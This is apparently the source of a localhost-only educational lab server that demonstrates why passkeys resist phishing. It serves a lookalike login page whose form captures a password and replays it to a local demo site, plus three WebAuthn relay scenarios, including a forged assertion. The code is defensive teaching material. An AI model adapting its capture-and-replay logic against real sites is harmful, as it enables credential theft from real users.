/**
 * AegisKey Phishing-Resistance Comparison — Simulated Attacker Lab (Port 8082, localhost ONLY)
 *
 * SAFETY & EDUCATIONAL GUARDRAILS:
 * - Binds strictly to 127.0.0.1:8082 (never exposed to external interfaces).
 * - Hard-coded allowlist: ONLY ever targets http://localhost:8081 (the local Demo RP).
 *   Refuses any other target with HTTP 403 Forbidden.
 * - Never contacts real websites, never uses real brand names, never persists real credentials.
 * - Logs only to local stdout/console.
 */

const http = require('http');

const BIND_HOST = '127.0.0.1';
const BIND_PORT = 8082;
const ALLOWED_TARGET_ORIGIN = 'http://localhost:8081';

function assertAllowedTarget(targetUrl) {
  let parsed;
  try {
    parsed = new URL(targetUrl);
  } catch {
    throw new Error('Refused: invalid target URL.');
  }
  if (parsed.origin !== ALLOWED_TARGET_ORIGIN) {
    throw new Error(`Refused: phishing-lab only targets ${ALLOWED_TARGET_ORIGIN}`);
  }
  return parsed.toString();
}

function readJsonBody(req) {
  return new Promise((resolve, reject) => {
    let raw = '';
    req.on('data', (chunk) => {
      raw += chunk;
      if (raw.length > 65536) {
        reject(new Error('Payload too large'));
      }
    });
    req.on('end', () => {
      try {
        resolve(raw ? JSON.parse(raw) : {});
      } catch {
        reject(new Error('Invalid JSON'));
      }
    });
    req.on('error', reject);
  });
}

function sendJson(res, status, obj) {
  res.writeHead(status, { 'Content-Type': 'application/json; charset=utf-8' });
  res.end(JSON.stringify(obj));
}

const ATTACKER_HTML = `<!DOCTYPE html>
<html lang="en">
<head>
  <meta charset="UTF-8" />
  <meta name="viewport" content="width=device-width, initial-scale=1.0" />
  <title>SIMULATED ATTACKER SITE — Educational Phishing Lab (Port 8082)</title>
  <style>
    * { box-sizing: border-box; }
    body { margin: 0; font-family: -apple-system, BlinkMacSystemFont, 'Segoe UI', Roboto, sans-serif; background: #f1f5f9; color: #0f172a; padding: 24px 16px; }
    .lab-warning { max-width: 820px; margin: 0 auto 14px; background: #fef2f2; border: 2px solid #dc2626; color: #991b1b; padding: 12px 16px; border-radius: 10px; font-weight: 700; font-size: 13px; text-align: center; }
    .container { max-width: 820px; margin: 0 auto; }
    header { background: #0f172a; color: #f8fafc; padding: 20px 24px; border-radius: 14px; margin-bottom: 18px; display: flex; justify-content: space-between; align-items: center; flex-wrap: wrap; gap: 10px; }
    header h1 { margin: 0; font-size: 20px; }
    header p { margin: 4px 0 0; font-size: 13px; color: #94a3b8; }
    .badge { padding: 4px 10px; border-radius: 999px; font-size: 12px; font-weight: 700; background: #7f1d1d; color: #fecaca; border: 1px solid #ef4444; }
    .grid { display: grid; grid-template-columns: 1fr 1fr; gap: 18px; }
    @media (max-width: 680px) { .grid { grid-template-columns: 1fr; } }
    .card { background: #ffffff; border: 1px solid #e2e8f0; border-radius: 12px; padding: 20px; }
    .card h2 { margin: 0 0 6px; font-size: 17px; }
    .hint { margin: 0 0 12px; font-size: 13px; color: #64748b; }
    label { display: block; font-size: 13px; font-weight: 600; margin-bottom: 4px; }
    input { width: 100%; padding: 9px 11px; border: 1px solid #cbd5e1; border-radius: 8px; font-size: 14px; margin-bottom: 10px; }
    button { width: 100%; padding: 10px 14px; border: none; border-radius: 8px; font-size: 13.5px; font-weight: 600; cursor: pointer; margin-bottom: 8px; }
    .btn-danger { background: #b91c1c; color: #ffffff; }
    .btn-primary { background: #2563eb; color: #ffffff; }
    .btn-secondary { background: #0f766e; color: #ffffff; }
    .btn-slate { background: #334155; color: #ffffff; }
    .box { margin-top: 10px; padding: 12px; border-radius: 8px; background: #0f172a; color: #e2e8f0; font-family: ui-monospace, Menlo, monospace; font-size: 12px; white-space: pre-wrap; word-break: break-word; }
  </style>
</head>
<body>
  <div class="lab-warning" role="alert">
    SIMULATED ATTACKER SITE — EDUCATIONAL DEMO ONLY (Localhost Lab targeting ONLY http://localhost:8081)
  </div>

  <div class="container">
    <header>
      <div>
        <h1>Demo Website (Lookalike Copy)</h1>
        <p>Fake Site Address: <code id="attacker-origin"></code> &middot; Real Site: <code>http://localhost:8081</code></p>
      </div>
      <span class="badge">SIMULATED ATTACKER</span>
    </header>

    <div class="grid">
      <!-- PASSWORD PHISHING PATH -->
      <section class="card">
        <h2>Sign In with Password (Fake Form)</h2>
        <p class="hint">Captures your username and password and replays them on http://localhost:8081.</p>
        <form id="phish-pw-form">
          <label for="phish-username">Username / Email</label>
          <input id="phish-username" type="text" placeholder="alice@demo.local" required />
          <label for="phish-password">Password</label>
          <input id="phish-password" type="password" placeholder="Enter password" required />
          <button type="submit" class="btn-danger" id="btn-phish-pw">Sign in with Password</button>
        </form>
        <div id="pw-capture-box" class="box">Waiting for password submission...</div>
      </section>

      <!-- PASSKEY PHISHING PATH (3 VARIANTS) -->
      <section class="card">
        <h2>Passkey Phishing Tests (3 Scenarios)</h2>
        <p class="hint">Shows how passkeys protect you on fake or lookalike websites.</p>
        <button type="button" class="btn-primary" id="btn-pk-variant-1">
          Test 1: Request passkey for real site (localhost)
        </button>
        <button type="button" class="btn-secondary" id="btn-pk-variant-2">
          Test 2: Request passkey for fake site domain
        </button>
        <button type="button" class="btn-slate" id="btn-pk-variant-3">
          Test 3: Relay real sign-in request from fake site
        </button>
        <div id="pk-result-box" class="box">Click a scenario to test passkey phishing protection...</div>
      </section>
    </div>
  </div>

  <script>
    document.getElementById('attacker-origin').textContent = window.location.origin;
    const pwBox = document.getElementById('pw-capture-box');
    const pkBox = document.getElementById('pk-result-box');

    function b64UrlToBuf(s) {
      const b64 = s.replace(/-/g, '+').replace(/_/g, '/');
      const pad = '='.repeat((4 - (b64.length % 4)) % 4);
      const bin = atob(b64 + pad);
      const out = new Uint8Array(bin.length);
      for (let i = 0; i < bin.length; i++) out[i] = bin.charCodeAt(i);
      return out.buffer;
    }

    function bufToB64Url(buf) {
      const bytes = buf instanceof Uint8Array ? buf : new Uint8Array(buf);
      let bin = '';
      for (let i = 0; i < bytes.byteLength; i++) bin += String.fromCharCode(bytes[i]);
      return btoa(bin).replace(/\\+/g, '-').replace(/\\//g, '_').replace(/=+$/g, '');
    }

    // PASSWORD PATH: Capture + Replay against http://localhost:8081
    document.getElementById('phish-pw-form').addEventListener('submit', async (e) => {
      e.preventDefault();
      const username = document.getElementById('phish-username').value.trim();
      const password = document.getElementById('phish-password').value;

      const res = await fetch('/attacker/replay-password', {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({ username, password }),
      });
      const data = await res.json();
      pwBox.textContent =
        'Attacker captured: username="' + username + '", password="' + password + '"\\n' +
        'Replay against http://localhost:8081: ' +
        (data.replaySuccess ? 'LOGIN SUCCEEDED (HTTP ' + data.status + ')' : 'FAILED (' + (data.error || data.status) + ')');
    });

    // VARIANT 1: Ask for passkey for real RP ID ("localhost")
    document.getElementById('btn-pk-variant-1').addEventListener('click', async () => {
      pkBox.textContent = 'Variant 1: Requesting real challenge & asking for rpId="localhost"...';
      try {
        const optRes = await fetch('/attacker/relay/options', {
          method: 'POST',
          headers: { 'Content-Type': 'application/json' },
          body: JSON.stringify({}),
        });
        const opts = await optRes.json();
        await navigator.credentials.get({
          publicKey: {
            challenge: b64UrlToBuf(opts.publicKey.challenge),
            rpId: 'localhost',
            timeout: 5000,
          },
        });
        pkBox.textContent = 'Variant 1 UNEXPECTED SUCCESS';
      } catch (err) {
        pkBox.textContent = 'Variant 1 BLOCKED (' + err.name + '): ' + err.message;
      }
    });

    // VARIANT 2: Ask for passkey for attacker's own RP ID
    document.getElementById('btn-pk-variant-2').addEventListener('click', async () => {
      const ownRpId = window.location.hostname;
      pkBox.textContent = 'Variant 2: Asking for attacker own rpId="' + ownRpId + '"...';
      try {
        const ac = new AbortController();
        setTimeout(() => ac.abort(), 500);
        await navigator.credentials.get({
          signal: ac.signal,
          publicKey: {
            challenge: new Uint8Array(32),
            rpId: ownRpId,
            timeout: 5000,
          },
        });
        pkBox.textContent = 'Variant 2 UNEXPECTED SUCCESS';
      } catch (err) {
        pkBox.textContent = 'Variant 2 BLOCKED (no credential for ' + ownRpId + ' — ' + err.name + '): ' + err.message;
      }
    });

    // VARIANT 3: Relay real challenge, sign/wrap with attacker's origin -> real site rejects ("origin mismatch")
    document.getElementById('btn-pk-variant-3').addEventListener('click', async () => {
      pkBox.textContent = 'Variant 3: Forwarding real challenge with attacker origin ' + window.location.origin + '...';
      try {
        const optRes = await fetch('/attacker/relay/options', {
          method: 'POST',
          headers: { 'Content-Type': 'application/json' },
          body: JSON.stringify({}),
        });
        const opts = await optRes.json();
        const clientData = new TextEncoder().encode(JSON.stringify({
          type: 'webauthn.get',
          challenge: opts.publicKey.challenge,
          origin: window.location.origin,
          crossOrigin: false,
        }));
        const fakeAssertion = {
          id: 'relayed-cred-id',
          rawId: 'relayed-cred-id',
          type: 'public-key',
          response: {
            clientDataJSON: bufToB64Url(clientData),
            authenticatorData: bufToB64Url(new Uint8Array(37)),
            signature: bufToB64Url(new Uint8Array(64)),
          },
          clientExtensionResults: {},
        };
        const verifyRes = await fetch('/attacker/relay/verify', {
          method: 'POST',
          headers: { 'Content-Type': 'application/json' },
          body: JSON.stringify({ ceremonyId: opts.ceremonyId, credential: fakeAssertion }),
        });
        const verifyData = await verifyRes.json();
        pkBox.textContent =
          'Variant 3 REJECTED by http://localhost:8081 (HTTP ' + verifyData.status + '): ' +
          (verifyData.body && verifyData.body.error ? verifyData.body.error : JSON.stringify(verifyData.body));
      } catch (err) {
        pkBox.textContent = 'Variant 3 ERROR: ' + err.message;
      }
    });
  </script>
</body>
</html>`;

const server = http.createServer(async (req, res) => {
  try {
    const urlPath = (req.url || '/').split('?')[0];

    if (req.method === 'GET' && urlPath === '/') {
      res.writeHead(200, { 'Content-Type': 'text/html; charset=utf-8' });
      res.end(ATTACKER_HTML);
      return;
    }

    if (req.method === 'POST' && urlPath === '/attacker/replay-password') {
      const body = await readJsonBody(req);
      const target = body.target || `${ALLOWED_TARGET_ORIGIN}/api/password/login`;
      try {
        assertAllowedTarget(target);
      } catch (e) {
        sendJson(res, 403, { error: e.message });
        return;
      }

      console.log(`[PHISHING-LAB DEMO] Captured demo password for username=${body.username}`);
      const upstream = await fetch(target, {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({ username: body.username, password: body.password }),
      });
      const upstreamBody = await upstream.json().catch(() => ({}));
      sendJson(res, 200, {
        captured: true,
        username: body.username,
        replaySuccess: upstream.ok && Boolean(upstreamBody.authenticated),
        status: upstream.status,
        error: upstreamBody.error || null,
      });
      return;
    }

    if (req.method === 'POST' && urlPath === '/attacker/relay/options') {
      const body = await readJsonBody(req);
      const target = body.target || `${ALLOWED_TARGET_ORIGIN}/api/login/options`;
      try {
        assertAllowedTarget(target);
      } catch (e) {
        sendJson(res, 403, { error: e.message });
        return;
      }
      const upstream = await fetch(target, {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify(body.username ? { username: body.username } : {}),
      });
      const data = await upstream.json();
      sendJson(res, upstream.status, data);
      return;
    }

    if (req.method === 'POST' && urlPath === '/attacker/relay/verify') {
      const body = await readJsonBody(req);
      const target = body.target || `${ALLOWED_TARGET_ORIGIN}/api/login/verify`;
      try {
        assertAllowedTarget(target);
      } catch (e) {
        sendJson(res, 403, { error: e.message });
        return;
      }
      const upstream = await fetch(target, {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({ ceremonyId: body.ceremonyId, credential: body.credential }),
      });
      const upstreamBody = await upstream.json().catch(() => ({}));
      sendJson(res, 200, {
        relaySuccess: upstream.ok && Boolean(upstreamBody.authenticated),
        status: upstream.status,
        body: upstreamBody,
      });
      return;
    }

    sendJson(res, 404, { error: 'Not found' });
  } catch (err) {
    sendJson(res, 500, { error: err.message });
  }
});

if (require.main === module) {
  server.listen(BIND_PORT, BIND_HOST, () => {
    console.log(`[PHISHING-LAB] Educational demo listening on http://${BIND_HOST}:${BIND_PORT} (allowlist: ${ALLOWED_TARGET_ORIGIN})`);
  });
}

module.exports = { server, assertAllowedTarget, ALLOWED_TARGET_ORIGIN };
